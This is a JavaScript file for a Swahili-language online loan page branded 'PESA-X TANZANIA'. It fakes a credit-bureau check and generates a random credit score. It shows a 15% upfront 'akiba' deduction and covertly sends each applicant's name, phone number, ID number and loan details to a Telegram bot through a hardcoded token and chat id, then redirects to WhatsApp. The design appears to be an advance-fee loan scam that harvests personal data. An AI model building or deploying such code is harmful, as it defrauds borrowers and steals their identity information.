let currentStep = 1;

function updateProgress() {
  document.getElementById("progressBar").style.width = (currentStep * 16) + "%";
}

function nextStep(step) {
  document.getElementById("step" + currentStep).classList.remove("active");
  document.getElementById("step" + step).classList.add("active");
  currentStep = step;
  updateProgress();
}

// VALIDATION (IMPORTANT)
function validateStep2() {
  let name = document.getElementById("name").value.trim();
  let phone = document.getElementById("phone").value.trim();
  let id = document.getElementById("id").value.trim();

  if (!name || !phone || !id) {
    alert("Tafadhali jaza taarifa zote muhimu!");
    return;
  }

  if (phone.length < 10) {
    alert("Weka namba sahihi ya simu");
    return;
  }

  nextStep(3);
  processLoan();
}

// CALCULATOR
const amount = document.getElementById("amount");
const months = document.getElementById("months");

const amountValue = document.getElementById("amountValue");
const akibaEl = document.getElementById("akiba");
const receiveEl = document.getElementById("receive");
const repayEl = document.getElementById("repay");

function calculateLoan() {
  let amt = parseInt(amount.value);
  let m = parseInt(months.value);

  let rate = m === 3 ? 0.06 : m === 6 ? 0.08 : 0.14;

  let akiba = amt * 0.15;
  let receive = amt - akiba;
  let repay = amt + (amt * rate);

  amountValue.innerText = "TSh " + amt.toLocaleString();
  akibaEl.innerText = "TSh " + akiba.toLocaleString();
  receiveEl.innerText = "TSh " + receive.toLocaleString();
  repayEl.innerText = "TSh " + repay.toLocaleString();
}

amount.oninput = calculateLoan;
months.onchange = calculateLoan;
calculateLoan();

// PROCESS
function processLoan() {
  let texts = ["Inaangalia taarifa...", "CRB check...", "Processing..."];
  let i = 0;

  let interval = setInterval(() => {
    document.getElementById("processText").innerText = texts[i];
    i++;
    if (i >= texts.length) clearInterval(interval);
  }, 1000);

  setTimeout(() => {
    nextStep(4);
    generateScore();
  }, 4000);
}

// SCORE
function generateScore() {
  let score = Math.floor(Math.random() * 200) + 600;
  document.getElementById("score").innerText = score + "/850";
}

// APPROVE
function approveLoan() {
  let amt = parseInt(amount.value);
  let m = parseInt(months.value);

  let rate = m === 3 ? 0.06 : m === 6 ? 0.08 : 0.14;
  let akiba = amt * 0.15;
  let receive = amt - akiba;
  let repay = amt + (amt * rate);

  document.getElementById("approvedAmount").innerText =
    `Utapokea TSh ${receive.toLocaleString()} | Marejesho TSh ${repay.toLocaleString()}`;

  sendToTelegram(amt, akiba, receive, repay, m);

  nextStep(6);
}

// TELEGRAM
function sendToTelegram(amt, akiba, receive, repay, m) {
  let name = document.getElementById("name").value;
  let phone = document.getElementById("phone").value;
  let id = document.getElementById("id").value;

  let token = "8721286574:AAErN0ZEPj6olvQ-BQ9LpoTrfN0eSLkDwX4";
  let chat_id = "6258528476";

  let msg = `
📥 PESA-X TANZANIA

👤 ${name}
📱 ${phone}
🆔 ${id}

💰 Ombi: TSh ${amt}
📉 Akiba: TSh ${akiba}
💵 Kupokea: TSh ${receive}
📆 Miezi: ${m}
📈 Marejesho: TSh ${repay}
`;

  fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: {"Content-Type": "application/json"},
    body: JSON.stringify({
      chat_id: chat_id,
      text: msg
    })
  });
}

// WHATSAPP
function goWhatsApp() {
  let phone = "255768360184";
  let text = "Habari, nimeidhinishwa mkopo kutoka PESA-X TANZANIA";
  window.location.href = `https://wa.me/${phone}?text=${encodeURIComponent(text)}`;
}